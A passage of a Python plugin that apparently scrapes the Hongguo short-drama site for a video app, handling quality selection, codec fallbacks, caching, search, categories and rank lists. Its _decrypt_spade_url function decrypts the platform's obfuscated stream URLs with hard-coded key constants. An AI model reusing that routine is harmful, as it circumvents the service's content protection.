                    if all_empty:
                        # 签名和裸请求都空 = 取流口整条下线, 别再换域名/换凭证折腾,
                        # 直接走官网直链, 也避免首播被重试拖到十几秒。
                        fallback = _hg_web_model(video_id, deadline)
                        if fallback is not None:
                            _WEB_DIRECT_UNTIL = time.time() + 600
                            return fallback
                    raise HongguoPluginError("; ".join(errors) or "取流失败")
                # 少数新剧只回 bytevc2(H.266), 播放器解不了; 换备用接口要一条可解码线路。
                model = _hg_prefer_playable_model(model)
                _hg_host_mark(host, True)
                return model
            except Exception as exc:
                last_err = exc
                _hg_host_mark(host, False)
                continue
    # 最后一层兜底: App 取流口整条下线时, 用官网网页版明文 MP4 直链。
    fallback = _hg_web_model(video_id, deadline)
    if fallback is not None:
        _WEB_DIRECT_UNTIL = time.time() + 600
        return fallback
    raise HongguoPluginError("取流接口域名全部失败: %s" % last_err)


def _video_model_parse(response: Any, video_id: str) -> dict[str, Any]:
    response_data = _json_response(response)
    data = response_data.get("data") or {}
    if not isinstance(data, Mapping):
        raise HongguoPluginError("video_model 数据为空")
    entry: Any = data.get(video_id)
    if entry is None:
        for value in data.values():
            if isinstance(value, Mapping):
                entry = value
                break
            if isinstance(value, list) and value and isinstance(value[0], Mapping):
                entry = value[0]
                break
    if not isinstance(entry, Mapping):
        entry = data
    raw_model = entry.get("video_model") if isinstance(entry, Mapping) else None
    if raw_model is None:
        raw_model = data.get("video_model")
    if isinstance(raw_model, str):
        try:
            raw_model = json.loads(raw_model)
        except ValueError as exc:
            raise HongguoPluginError("video_model JSON 无效") from exc
    if not isinstance(raw_model, Mapping):
        raise HongguoPluginError("video_model 为空")
    return dict(raw_model)

def _video_list_from_model(model: Mapping[str, Any]) -> Any:
    for key in ("video_list", "dynamic_video_list"):
        if model.get(key) is not None:
            return model[key]
    dynamic = model.get("dynamic_video")
    if isinstance(dynamic, Mapping):
        for key in ("dynamic_video_list", "video_list", "list"):
            if dynamic.get(key) is not None:
                return dynamic[key]
    video_info = model.get("video_info")
    if isinstance(video_info, Mapping):
        data = video_info.get("data")
        if isinstance(data, Mapping):
            return _video_list_from_model(data)
    data = model.get("data")
    if isinstance(data, Mapping):
        return _video_list_from_model(data)
    return None


_QUALITY_ORDER = ("2160", "1440", "1080", "720", "576", "540", "480", "360")

def _int(value: Any) -> int:
    match = re.search(r"\d+", _text(value))
    return int(match.group()) if match else 0

def _quality(value: Any) -> str:
    text = _text(value).lower()
    match = re.search(r"(2160|1440|1080|720|576|540|480|360)", text)
    return match.group(1) if match else "1080"

# 取流口每条线路只给 quality_type 数字, 没有 definition 字段;
# 不映射的话 5 档会全部落到默认 1080 上互相覆盖(最后一条是最低档)。
_QTYPE_TO_Q = {"0": "2160", "2": "1440", "1": "1080",
               "10": "720", "20": "540", "30": "480", "40": "360"}

def _select_quality(video_list: Any, wanted: str = "1080") -> tuple[str, dict[str, Any]]:
    def rows_from(value: Any, hinted_quality: str = "") -> list[tuple[str, dict[str, Any]]]:
        if isinstance(value, list):
            result: list[tuple[str, dict[str, Any]]] = []
            for item in value:
                result.extend(rows_from(item, hinted_quality))
            return result
        if not isinstance(value, Mapping):
            return []
        if any(
            key in value
            for key in (
                "main_url",
                "backup_url",
                "backup_url_1",
                "play_addr",
                "spade_a",
                "encrypt_info",
            )
        ):
            return [(hinted_quality, dict(value))]
        result = []
        for key, item in value.items():
            if key in {"dynamic_video", "video_info", "data"} and isinstance(item, Mapping):
                result.extend(rows_from(item, hinted_quality))
                continue
            if key in {"video_list", "dynamic_video_list", "list"}:
                result.extend(rows_from(item, _quality(key)))
                continue
            if isinstance(item, (Mapping, list)):
                result.extend(rows_from(item, _quality(key)))
        return result

    candidates = rows_from(video_list)
    rows: dict[str, dict[str, Any]] = {}
    for hinted_quality, item in candidates:
        definition = _quality(
            item.get("definition")
            or item.get("vheight")
            or (item.get("video_meta") or {}).get("definition")
            or _QTYPE_TO_Q.get(str(item.get("quality_type") or ""), "")
            or hinted_quality
        )
        rows[definition] = item
    if not rows:
        raise HongguoPluginError("播放模型没有清晰度")
    requested = _quality(wanted)
    order = [requested] + [item for item in _QUALITY_ORDER if item != requested]
    for definition in order:
        if definition in rows:
            return definition, rows[definition]
    definition = max(rows, key=lambda item: _int(item))
    return definition, rows[definition]

def _fallback_api_value(value: Any) -> str:
    if isinstance(value, Mapping):
        return _first(
            value.get("fallback_api"),
            value.get("url"),
            value.get("api"),
            value.get("data"),
        )
    if isinstance(value, (list, tuple)):
        for item in value:
            result = _fallback_api_value(item)
            if result:
                return result
        return ""
    text = _text(value)
    if text.startswith("{"):
        try:
            decoded = json.loads(text)
        except ValueError:
            decoded = {}
        if decoded:
            return _fallback_api_value(decoded)
    return text if len(text) > 10 else ""

def _decrypt_spade_url(value: str, key_seed: bytes) -> str:
    raw = _b64(value)
    if len(raw) < 20 or raw[0] != 0xA8 or raw[2:4] != b"\x01\x00":
        raise HongguoPluginError("spade URL 头无效")
    cipher_data = raw[4 : len(raw) - (len(raw) - 4) % 16]
    if not cipher_data:
        raise HongguoPluginError("spade URL 密文为空")
    constants = bytes.fromhex(
        "4dd4c2e6b83162090e52b3c7a6733ba4"
        "1cb2462b829ab58a196b39db57177524"
        "f49baf7f08e8d68d26a72e37c1a95a2f"
        "1f05a51892aef2949732b62a38aadd58"
    )
    first = hashlib.sha512(key_seed).digest()
    second = hashlib.sha512(first + constants).digest()
    plaintext = _aes_cbc_decrypt(second[:16], second[16:32], cipher_data)
    if plaintext:
        padding = plaintext[-1]
        if 1 <= padding <= 16 and padding <= len(plaintext):
            plaintext = plaintext[:-padding]
    return plaintext.rstrip(b"\0").decode("utf-8", errors="replace")

def _parse_ref(value: str, prefix: str) -> str:
    if not value.startswith(prefix):
        raise HongguoPluginError("播放引用无效")
    raw = value[len(prefix) :]
    if not raw or not _VIDEO_ID.fullmatch(raw):
        raise HongguoPluginError("播放引用格式无效")
    return raw

def _key_seed_from_model(model: Mapping[str, Any]) -> bytes:
    value = _text(model.get("key_seed"))
    if value:
        return _b64(value)
    for key in ("dynamic_video", "video_info", "data"):
        nested = model.get(key)
        if isinstance(nested, Mapping):
            result = _key_seed_from_model(nested)
            if result:
                return result
    return b""

# 上游 2026-11 起给部分新剧只压 bytevc2(H.266), 主流播放器都解不了。
_HG_UNPLAYABLE_CODECS = frozenset({"bytevc2", "bvc2"})


def _hg_model_codec_types(model: Mapping[str, Any]) -> set[str]:
    """收集取流模型里所有视频线路的编码类型。"""
    rows = _video_list_from_model(model)
    result: set[str] = set()

    def walk(value: Any) -> None:
        if isinstance(value, list):
            for item in value:
                walk(item)
            return
        if not isinstance(value, Mapping):
            return
        meta = value.get("video_meta")
        if isinstance(meta, Mapping):
            codec = _text(meta.get("codec_type")).lower()
            if codec:
                result.add(codec)
        codec = _text(value.get("codec_type")).lower()
        if codec:
            result.add(codec)
        for nested in value.values():
            if isinstance(nested, (Mapping, list)):
                walk(nested)

    walk(rows)
    return result


def _hg_fallback_model(model: Mapping[str, Any], fallback_api: str, codec: str) -> dict[str, Any] | None:
    """用备用取流接口按指定 codec_type 换一份清晰度列表（1=h265, 3=bytevc1）。"""
    url = fallback_api
    if re.search(r"codec_type=\d+", url):
        url = re.sub(r"codec_type=\d+", "codec_type=" + codec, url)
    else:
        url += ("&" if "?" in url else "?") + "codec_type=" + codec
    response = requests.get(url, headers={"User-Agent": APP_UA}, timeout=12)
    payload = _json_response(response)
    data = ((payload.get("video_info") or {}).get("data")) or {}
    if not isinstance(data, Mapping):
        return None
    raw_list = data.get("video_list")
    if isinstance(raw_list, Mapping):
        items = [dict(item) for item in raw_list.values() if isinstance(item, Mapping)]
    elif isinstance(raw_list, list):
        items = [dict(item) for item in raw_list if isinstance(item, Mapping)]
    else:
        return None
    items = [item for item in items if item.get("main_url")]
    if not items:
        return None
    return {
        "video_list": items,
        "key_seed": data.get("key_seed") or model.get("key_seed"),
    }


def _hg_prefer_playable_model(model: Mapping[str, Any]) -> dict[str, Any]:
    """主接口全是 bvc2 时, 改用备用接口取 bytevc1/h265 线路; 其它情况原样返回。"""
    try:
        codecs = _hg_model_codec_types(model)
        if not codecs or codecs - _HG_UNPLAYABLE_CODECS:
            return dict(model)
        fallback_api = _fallback_api_value(
            model.get("fallback_api") or model.get("fallback_api_ab")
        )
        if not fallback_api:
            return dict(model)
        for codec in ("3", "1"):
            try:
                alt = _hg_fallback_model(model, fallback_api, codec)
            except Exception:
                continue
            if not alt:
                continue
            alt_codecs = _hg_model_codec_types(alt)
            if alt_codecs and not (alt_codecs & _HG_UNPLAYABLE_CODECS):
                return alt
    except Exception:
        pass
    return dict(model)

def _page(url, timeout=30, attempts=3):
    last_err = None
    for attempt in range(max(1, attempts)):
        try:
            r = requests.get(
                url,
                headers={
                    "User-Agent": UA,
                    "Accept-Language": "zh-CN,zh;q=0.9",
                    "Accept": "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8",
                    "Cache-Control": "no-cache",
                },
                timeout=timeout,
            )
            r.raise_for_status()
            r.encoding = r.encoding or "utf-8"
            if not r.text or "_ROUTER_DATA" not in r.text:
                raise RuntimeError("empty or invalid page")
            return r.text
        except Exception as err:
            last_err = err
            if attempt + 1 < max(1, attempts):
                try:
                    time.sleep(0.6 * (attempt + 1))
                except Exception:
                    pass
    raise RuntimeError("page fetch failed: %s" % last_err)

def _data(url, timeout=30, attempts=3):
    html = _page(url, timeout=timeout, attempts=attempts)
    m = re.search(r"(?:window\.)?_ROUTER_DATA\s*=\s*", html)
    if not m:
        return {}
    try:
        return json.JSONDecoder().raw_decode(html[m.end():])[0]
    except (ValueError, TypeError):
        return {}

def _item(x):
    x = x or {}
    vd = x.get("video_data") if isinstance(x.get("video_data"), dict) else x
    sid = str(
        vd.get("series_id")
        or x.get("series_id")
        or x.get("keyword")
        or vd.get("keyword")
        or ""
    )
    name = str(
        vd.get("series_title")
        or vd.get("series_name")
        or x.get("series_name")
        or x.get("name")
        or "未命名"
    )
    count = vd.get("episode_cnt") or x.get("episode_cnt") or 0
    pic = str(vd.get("series_cover") or x.get("series_cover") or "")
    intro = str(vd.get("series_intro") or x.get("series_intro") or "")
    return {
        "vod_id": sid,
        "vod_name": name,
        "vod_pic": pic,
        "vod_remarks": ("全%s集" % count) if count else "",
        "vod_content": intro,
    }

def _cat_item(x):
    return _item(x)

def _filter_group(key, name, values):
    return {"key": key, "name": name, "value": [{"n": n, "v": v} for n, v in values]}


# ==================== 筛选表(按官网当前真实分类体系) ====================
# 站点已把旧的 topic/background/setting/time 四组参数全部废弃(只剩零星几个 legacy topic 还能命中),
# 现在唯一的筛选维度是路径式"全部分类": /category/<contentType>/<selector_item_id>。
# 这里直接读官网 SSR 的 selectorList, 失效时用内置表兜底, 免得上游再改分类表后筛选项全废。
_CATEGORY_TYPE = {
    "all": "real-drama",
    "comic": "comic-drama",
    "ai_comic": "ai-drama",
}
_SELECTOR_FALLBACK = {
    "real-drama": [
        ("爱情", "romance"), ("年代", "period"), ("逆袭", "comeback"), ("传奇", "legend"),
        ("成长", "growth"), ("家庭", "family"), ("家族", "clan"), ("萌宝", "cute-kids"),
        ("悬疑", "suspense"), ("惊悚", "thriller"), ("恐怖", "horror"), ("志怪", "supernatural"),
        ("古装", "costume"), ("玄幻", "fantasy"), ("奇幻", "wonder"), ("都市", "urban"),
        ("青春", "youth"), ("喜剧", "comedy"), ("科幻", "sci-fi"), ("灾难", "disaster"),
        ("动作冒险", "action-adventure"), ("战争", "war"), ("综艺", "variety"), ("剧情", "drama"),
    ],
    "comic-drama": [
        ("脑洞", "creative"), ("玄幻", "fantasy"), ("剧情", "drama"), ("末世", "apocalypse"),
        ("豪门", "wealthy-family"), ("奇幻", "wonder"), ("科幻", "sci-fi"), ("冒险", "adventure"),
    ],
    "ai-drama": [
        ("脑洞", "creative"), ("玄幻", "fantasy"), ("剧情", "drama"), ("末世", "apocalypse"),
        ("豪门", "wealthy-family"), ("奇幻", "wonder"), ("科幻", "sci-fi"), ("冒险", "adventure"),
    ],
}
_SELECTOR_TTL = 6 * 3600
_HOME_TTL = 10 * 60
_UI_CACHE_LOCK = threading.RLock()
_UI_CACHE_MEM: dict[str, Any] = {}
_UI_CACHE_PATH = ""


def _ui_cache_path() -> str:
    global _UI_CACHE_PATH
    if _UI_CACHE_PATH and os.path.isdir(os.path.dirname(_UI_CACHE_PATH)):
        return _UI_CACHE_PATH
    try:
        _UI_CACHE_PATH = os.path.join(_hg_cache_dir(), "hg_ui_cache.json")
    except Exception:
        _UI_CACHE_PATH = ""
    return _UI_CACHE_PATH


def _ui_cache_get(name: str, ttl: float):
    """读界面缓存(先内存后磁盘), 过期返回 None。"""
    entry = _ui_cache_entry(name)
    if not entry or not entry[1]:
        return None
    if time.time() - entry[0] >= ttl:
        return None
    return entry[1]


def _ui_cache_entry(name: str):
    """读界面缓存原始条目 (时间戳, 值), 不管是否过期; 供"秒开+后台刷新"使用。"""
    hit = _UI_CACHE_MEM.get(name)
    if hit:
        return hit
    path = _ui_cache_path()
    if not path:
        return None
    try:
        with open(path, "r", encoding="utf-8") as fh:
            blob = json.load(fh)
    except Exception:
        return None
    entry = blob.get(name)
    if not isinstance(entry, list) or len(entry) != 2:
        return None
    try:
        ts = float(entry[0])
    except (TypeError, ValueError):
        return None
    _UI_CACHE_MEM[name] = (ts, entry[1])
    return ts, entry[1]


def _ui_cache_put(name: str, value: Any) -> None:
    now = time.time()
    _UI_CACHE_MEM[name] = (now, value)
    path = _ui_cache_path()
    if not path:
        return
    with _UI_CACHE_LOCK:
        try:
            blob = {}
            try:
                with open(path, "r", encoding="utf-8") as fh:
                    blob = json.load(fh)
            except Exception:
                blob = {}
            blob[name] = [now, value]
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(blob, fh, ensure_ascii=False)
            os.replace(tmp, path)
        except Exception:
            pass


_HOME_REFRESHING = False
_SEL_REFRESHING: set[str] = set()
_REFRESH_LOCK = threading.RLock()


def _fetch_home_list() -> list:
    out = []
    try:
        # 首屏只等一次且 5s 封顶: 官网 SSR 偶发 20s 才回, 不能让"进源"陪着一起等。
        data = _data(SITE + "/", timeout=5, attempts=1)
        page = (data.get("loaderData") or {}).get("page") or {}
        seen = set()
        for sec in (page.get("homeSections") or []):
            for v in (sec.get("video_list") or []):
                it = _item(v)
                vid = str(it.get("vod_id") or "")
                if vid and vid not in seen:
                    seen.add(vid)
                    out.append(it)
    except Exception:
        out = []
    return out


def _refresh_home_async() -> None:
    global _HOME_REFRESHING
    with _REFRESH_LOCK:
        if _HOME_REFRESHING:
            return
        _HOME_REFRESHING = True

    def run() -> None:
        global _HOME_REFRESHING
        try:
            out = _fetch_home_list()
            if out:
                _ui_cache_put("home_list", out)
        except Exception:
            pass
        finally:
            with _REFRESH_LOCK:
                _HOME_REFRESHING = False

    try:
        threading.Thread(target=run, daemon=True).start()
    except Exception:
        with _REFRESH_LOCK:
            _HOME_REFRESHING = False


def _home_page_list() -> list:
    """首页聚合列表: 有旧缓存直接秒开并后台刷新, 首次启动也只等 5s。"""
    entry = _ui_cache_entry("home_list")
    if entry and entry[1]:
        if time.time() - entry[0] >= _HOME_TTL:
            _refresh_home_async()
        return entry[1]
    out = _fetch_home_list()
    if out:
        _ui_cache_put("home_list", out)
        return out
    return []


def _refresh_selector_async(content_type: str) -> None:
    with _REFRESH_LOCK:
        if content_type in _SEL_REFRESHING:
            return
        _SEL_REFRESHING.add(content_type)

    def run() -> None:
        try:
            items = _fetch_selector_items(content_type)
            if items:
                _ui_cache_put("sel_" + content_type, items)
        except Exception:
            pass
        finally:
            with _REFRESH_LOCK:
                _SEL_REFRESHING.discard(content_type)

    try:
        threading.Thread(target=run, daemon=True).start()
    except Exception:
        with _REFRESH_LOCK:
            _SEL_REFRESHING.discard(content_type)


def _fetch_selector_items(content_type: str) -> list:
    items = []
    try:
        data = _data(SITE + "/category/" + content_type, timeout=8, attempts=1)
        page = (data.get("loaderData") or {}).get("category_$") or {}
        for row in (page.get("selectorList") or []):
            for it in (row.get("items") or []):
                name = str(it.get("show_name") or "").strip()
                sid = str(it.get("selector_item_id") or "").strip()
                if name and sid and all(sid != v for _, v in items):
                    items.append((name, sid))
    except Exception:
        items = []
    return items


def _selector_items(content_type: str) -> list:
    """筛选表: 命中缓存直接用; 没有就用内置兜底表秒开, 官网表格后台刷新。"""
    cached = _ui_cache_get("sel_" + content_type, _SELECTOR_TTL)
    if cached:
        return cached
    fallback = list(_SELECTOR_FALLBACK.get(content_type) or [])
    stale = (_ui_cache_entry("sel_" + content_type) or (0, []))[1] or []
    # 兜底表本身就够用, 先返回不阻塞进源; 拉到的真实表格落盘给下次启动。
    _refresh_selector_async(content_type)
    return stale or fallback


_ENRICH_TTL = 600
_ENRICH_CACHE: dict[str, tuple[float, dict | None]] = {}
_ENRICH_LOCK = threading.RLock()
_SEARCH_TTL = 300
_SEARCH_CACHE: dict[str, tuple[float, list]] = {}
_SEARCH_LOCK = threading.RLock()
_ENRICH_SESSION = None
_ENRICH_SESSION_LOCK = threading.RLock()


def _enrich_session():
    """详情页补封面用长连接会话: 少一次 TLS 握手, 抖动时也少丢请求。"""
    global _ENRICH_SESSION
    with _ENRICH_SESSION_LOCK:
        if _ENRICH_SESSION is None:
            session = requests.Session()
            try:
                session.mount("https://", requests.adapters.HTTPAdapter(
                    pool_connections=8, pool_maxsize=8))
            except Exception:
                pass
            session.headers.update({
                "User-Agent": UA,
                "Accept": "text/html",
                "Accept-Language": "zh-CN,zh;q=0.9",
            })
            _ENRICH_SESSION = session
        return _ENRICH_SESSION


def _detail_card(series_id: str) -> dict | None:
    """给联想结果补详情卡片数据(封面/类型/集数)。

    联想接口对部分剧只给纯剧集 ID, 没有 video_data, 直接渲染就是空白封面(图二)。
    这里按 ID 拉一次详情页补全; 剧集不存在(404/500)返回 None, 由调用方剔除。
    """
    key = str(series_id or "")
    if not key:
        return None
    with _ENRICH_LOCK:
        hit = _ENRICH_CACHE.get(key)
    if hit and time.time() - hit[0] < _ENRICH_TTL:
        return hit[1]
    url = SITE + "/detail?series_id=" + quote(key, safe="")
    html = ""
    definite_miss = False
    for attempt in range(2):
        try:
            resp = _enrich_session().get(url, timeout=(3, 4))
            if resp.status_code == 200:
                html = resp.text or ""
            else:
                definite_miss = True
            break
        except Exception:
            # 超时/网络抖动不算"该剧不存在", 再试一次; 仍失败则不缓存, 下次搜索还能再试
            definite_miss = False
            if attempt == 0:
                try:
                    time.sleep(0.2)
                except Exception:
                    pass
    card = None
    if html and "_ROUTER_DATA" in html:
        try:
            match = re.search(r"(?:window\.)?_ROUTER_DATA\s*=\s*", html)
            data = json.JSONDecoder().raw_decode(html[match.end():])[0] if match else {}
            s = ((data.get("loaderData") or {}).get("detail_page") or {}).get("seriesDetail") or {}
            cover = str(s.get("series_cover") or "")
            if cover:
                card = {
                    "series_id": key,
                    "series_title": str(s.get("series_name") or ""),
                    "series_cover": cover,
                    "series_intro": str(s.get("series_intro") or ""),
                    "episode_cnt": s.get("episode_cnt") or len(s.get("vid_list") or []),
                }
        except Exception:
            card = None
    if card or definite_miss:
        with _ENRICH_LOCK:
            _ENRICH_CACHE[key] = (time.time(), card)
    return card


def _suggest_rows(key: str, count: int = 20) -> list:
    """官网联想接口(搜索页 SSR 路由已下线后的搜索数据源): 只保留能落到剧集的条目。

    带 video_data 的直接用; 只有纯数字 keyword(= 剧集ID)的保留, 聚合词(1_xxx)丢弃。
    """
    query_text = str(key)
    with _SEARCH_LOCK:
        hit = _SEARCH_CACHE.get(query_text)
    if hit and time.time() - hit[0] < _SEARCH_TTL:
        return hit[1]
    url = ("%s/incent_resource/suggestion?app_id=8662&web_id=1234567890123456789"
           "&query=%s&count=%d" % (SITE, quote(str(key), safe=""), count))
    for attempt in range(2):
        try:
            resp = requests.get(url, headers={"User-Agent": APP_UA}, timeout=6)
            data = json.loads(resp.text or "{}")
            rows = []
            seen_sid = set()
            for sug in data.get("suggest_list") or []:
                if not isinstance(sug, Mapping):
                    continue
                vd = sug.get("video_data") if isinstance(sug.get("video_data"), dict) else {}
                sid = str(vd.get("series_id") or "")
                if not sid:
                    kw = str(sug.get("keyword") or "")
                    if kw.isdigit() and len(kw) >= 10:
                        sid = kw
                    else:
                        continue
                if sid in seen_sid:
                    continue
                seen_sid.add(sid)
                rows.append({
                    "series_id": sid,
                    "series_title": str(vd.get("series_title") or sug.get("name") or ""),
                    "series_cover": str(vd.get("series_cover") or ""),
                    "series_intro": str(vd.get("series_intro") or ""),
                    "episode_cnt": vd.get("episode_cnt") or 0,
                })
            if rows:
                filled = _fill_search_cards(rows)
                with _SEARCH_LOCK:
                    if len(_SEARCH_CACHE) > 30:
                        _SEARCH_CACHE.pop(next(iter(_SEARCH_CACHE)), None)
                    _SEARCH_CACHE[query_text] = (time.time(), filled)
                return filled
        except Exception:
            pass
        try:
            time.sleep(0.4 * (attempt + 1))
        except Exception:
            pass
    return []


def _fill_search_cards(rows: list) -> list:
    """补齐联想结果缺失的封面(图二空白卡片)。

    联想接口只给纯剧集 ID 时拿不到封面; 这里按 ID 并发拉详情补全,
    拉不到的(剧不存在/详情不可用)直接剔除, 既不出空白卡也不出点开报错的条目。
    """
    missing = [r for r in rows if not r.get("series_cover")]
    if not missing:
        return rows
    cards = {}
    pool = None
    try:
        # 并发 4 路: 实测 8 路会被官网限流(部分请求 6s 才回), 4 路整体 <1s。
        pool = concurrent.futures.ThreadPoolExecutor(max_workers=4)
        futs = {str(r.get("series_id") or ""): pool.submit(_detail_card, r.get("series_id"))
                for r in missing}
        # 总预算 6s: 官网个别详情页会卡 5s 以上, 不能让整个搜索跟着一起等;
        # 超预算的行先剔除(不出空白卡), 后台线程跑完仍会写进详情缓存, 下次搜索直接命中。
        deadline = time.time() + 6.0
        for sid, fut in futs.items():
            try:
                cards[sid] = fut.result(timeout=max(0.1, deadline - time.time()))
            except Exception:
                cards[sid] = None
    except Exception:
        cards = {}
    finally:
        if pool is not None:
            try:
                pool.shutdown(wait=False, cancel_futures=True)
            except Exception:
                pass
    filled = []
    for row in rows:
        sid = str(row.get("series_id") or "")
        if not row.get("series_cover"):
            card = cards.get(sid)
            if not card:
                continue
            for field, value in card.items():
                if value and not row.get(field):
                    row[field] = value
        filled.append(row)
    return filled


def _search_loader(key: str) -> dict:
    """搜索: 官网联想接口优先, 再退回官网搜索页 SSR(旧路由已下线时会返回空)。"""
    rows = _suggest_rows(key)
    if rows:
        return {"searchList": rows, "totalCount": len(rows)}
    last = {}
    try:
        data = _data(SITE + "/search/" + quote(str(key), safe=""), timeout=10, attempts=1)
        page = (data.get("loaderData") or {}).get("search_(keyword)/page") or {}
        if page.get("searchList"):
            return page
        last = page or last
    except Exception:
        pass
    return last


def _category_loader(page: int, q: dict, path: str = "/category") -> dict:
    """分类页带重试；page=1 偶发空列表时多试几次。path 可换成官网路径式分类(如 /category/ai-drama)。"""
    page = max(1, int(page or 1))
    q = dict(q or {})
    if page > 1:
        q["page"] = str(page)
    query = urlencode(q)
    url = SITE + path + (("?" + query) if query else "")
    last = {}
    for attempt in range(2):
        try:
            # 分类页正常 1s 内回; 偶发 10s+ 卡顿时快速放弃, 壳会自己翻下一页重试。
            data = _data(url, timeout=6, attempts=1)
            p = (data.get("loaderData") or {}).get("category_$") or (data.get("loaderData") or {}).get("category_page") or {}
            rows = p.get("recommendList") or []
            if rows or page > 1:
                return p
            last = p or last
        except Exception:
            pass
        try:
            time.sleep(0.5 * (attempt + 1))
        except Exception:
            pass
    return last


# ==================== 热播榜单(官网 /rank/*) ====================
# 榜单数据不在 _ROUTER_DATA.content(SSR 里恒为空), 而是内嵌在 modern-run-router-data-fn
# 脚本的 data-fn-args 中; CDN 命中空壳的概率不低, 所以带随机参数重试到拿到 rankList 为止。
_RANK_TYPE = {
    "all": ("hot-drama", "热播总榜"),
    "real": ("hot-real-drama", "真人剧热播榜"),
    "comic": ("hot-comic-drama", "漫剧热播榜"),
    "ai": ("hot-ai-drama", "AI剧热播榜"),
}


def _rank_payload(text: str) -> dict:
    """从榜单页内嵌脚本里取出 payload(= 带 rankList / pagination 的字典)。"""
    text = text or ""
    # 新结构: 整页数据挂在 _ROUTER_DATA 里, 榜单在 loaderData["rank_xxx/page"].content
    pos = text.find("_ROUTER_DATA")
    if pos >= 0:
        start = text.find("{", pos)
        if start >= 0:
            try:
                data, _ = json.JSONDecoder().raw_decode(text[start:])
            except (ValueError, TypeError):
                data = None
            if isinstance(data, dict):
                for value in (data.get("loaderData") or {}).values():
                    content = value.get("content") if isinstance(value, dict) else None
                    if isinstance(content, dict) and content.get("rankList"):
                        return content
    # 旧结构: data-fn-args
    for tag in re.findall(r"<script[^>]*modern-run-router-data-fn[^>]*>", text):
        m = re.search(r"data-fn-args=([\"'])(.*?)\1", tag, re.S)
        if not m:
            continue
        try:
            args = json.loads(_html_unescape(m.group(2)))
        except (ValueError, TypeError):
            continue
        if isinstance(args, list) and len(args) >= 3 and isinstance(args[2], dict):
            return args[2]
    return {}


def _rank_loader(rank_key: str, page: int) -> dict:
    path = (_RANK_TYPE.get(rank_key) or _RANK_TYPE["all"])[0]
    page = max(1, int(page or 1))
    # 榜单页 CDN 空壳概率高且要重试好几轮, 命中 10 分钟缓存就不再等网络。
    cache_name = "rank_%s_%d" % (rank_key, page)
    fresh = _ui_cache_get(cache_name, 10 * 60)
    if isinstance(fresh, dict) and fresh.get("rankList"):
        return fresh
    last = {}
    for attempt in range(3):
        q = {"_r": "%d%d" % (int(time.time() * 1000), random.randint(100, 999))}
        if page > 1:
            q["page"] = str(page)
        try:
            resp = requests.get(SITE + "/rank/" + path + "?" + urlencode(q),
                                headers={"User-Agent": UA, "Cache-Control": "no-cache",
                                         "Accept-Language": "zh-CN,zh;q=0.9"},
                                timeout=6)
            p = _rank_payload(resp.text)
            if p.get("rankList"):
                _ui_cache_put(cache_name, p)
                return p
            last = p or last
        except Exception:
            pass
        try:
            time.sleep(0.5 * (attempt + 1))
        except Exception:
            pass
    # 本次都是空壳时用旧榜单兜底, 不让"榜单"分类变空白
    stale = (_ui_cache_entry(cache_name) or (0, {}))[1]
    if isinstance(stale, dict) and stale.get("rankList"):
        return stale
    return last


def _rank_item(x):
    x = x or {}
    rank = x.get("rank")
    heat = str(x.get("heatText") or "").strip()
    tags = [str(t) for t in (x.get("tags") or []) if t]
    intro = str(x.get("description") or "")
    if tags:
        intro = "【" + " / ".join(tags) + "】" + intro
    remarks = ("No.%s" % rank) if rank else ""
    if heat:
        remarks = (remarks + " · " + heat) if remarks else heat
    return {
        "vod_id": str(x.get("seriesId") or x.get("id") or ""),
        "vod_name": str(x.get("title") or "未命名"),
        "vod_pic": str(x.get("cover") or ""),
        "vod_remarks": remarks,
        "vod_content": intro,
    }


# ------------------------------------------------------------
# 多季合并: 站点把一部短剧拆成多季(第N部/第N季/裸数字结尾), 详情页只给
# season_info.series_group_id, 没有兄弟季列表。这里用「基名搜索 + 组号校验 +
# 缺失季定向探测」把同组各季拼在一起:
#   · 多季 -> 每季一条线路(固定超清) + 最前面「全季连播」;
#   · 单季 -> 原有五档画质线路不变。
# ------------------------------------------------------------
_HG_SEASON_RE = re.compile(r"第\s*([0-9]{1,3}|[一二三四五六七八九十]{1,3})\s*[季部]")
_HG_TAIL_RE = re.compile(r"(?:[\s·\-—_：:.、]+)?(?<![0-9])([0-9]{1,3}|[一二三四五六七八九十]{1,3})\s*$")
_HG_MAIN_TAIL_RE = re.compile(r"(?:[\s·\-—_]*)(?:[（(]\s*([0-9]{1,2})\s*[)）]|(?<![0-9])([0-9]{1,2}))\s*$")
_HG_TAIL_SEASON_RE = re.compile(r"(?<![0-9一二三四五六七八九十])([0-9]{1,3}|[一二三四五六七八九十]{1,3})\s*季\s*$")
_HG_CN = "零一二三四五六七八九十"
_HG_SEASON_CACHE: dict[str, tuple[float, list]] = {}
_HG_SEASON_TTL = 900


def _hg_cn(n: int) -> str:
    try:
        n = int(n)
    except Exception:
        return str(n)
    if n <= 10:
        return _HG_CN[n]
    if n < 20:
        return "十" + _HG_CN[n % 10]
    if n < 100:
        return _HG_CN[n // 10] + "十" + (_HG_CN[n % 10] if n % 10 else "")
    return str(n)


def _hg_num(t: Any) -> int:
    t = str(t or "")
    if t.isdigit():
        return int(t)
    if t == "十":
        return 10
    if t.startswith("十"):
        return 10 + (_HG_CN.index(t[1]) if len(t) > 1 and t[1] in _HG_CN else 0)
    if "十" in t:
        a, _, b = t.partition("十")
        return _HG_CN.index(a) * 10 + (_HG_CN.index(b) if b and b in _HG_CN else 0)
    return _HG_CN.index(t) if t in _HG_CN else 0


def _hg_split_title(name: str) -> tuple[str, str]:
    raw = str(name or "").strip()
    for sep in ("：", ":"):
        i = raw.find(sep)
        if 0 < i < len(raw) - 1:
            return raw[:i].strip(), raw[i + 1:].strip()
    return raw, ""


def _hg_season_no(name: str) -> int:
    m = _HG_SEASON_RE.search(name or "")
    if m:
        return _hg_num(m.group(1))
    ts = _HG_TAIL_SEASON_RE.search(name or "")
    if ts and len(str(name or "").strip()) - len(ts.group(0)) >= 4:
        n = _hg_num(ts.group(1))
        return n if 0 < n <= 99 else 0
    t = _HG_TAIL_RE.search(name or "")
    if t:
        n = _hg_num(t.group(1))
        return n if 0 < n <= 99 else 0
    main, sub = _hg_split_title(name or "")
    if sub:
        mm = _HG_MAIN_TAIL_RE.search(main)
        if mm:
            n = int(mm.group(1) or mm.group(2) or 0)
            return n if 0 < n <= 99 else 0
    return 0


def _hg_bare_style(name: str) -> bool:
    return not _HG_SEASON_RE.search(name or "")


def _hg_main_style(name: str) -> str:
    raw = str(name or "").strip()
    main, sub = _hg_split_title(raw)
    if not sub or not (4 <= len(main) <= 12):
        return ""
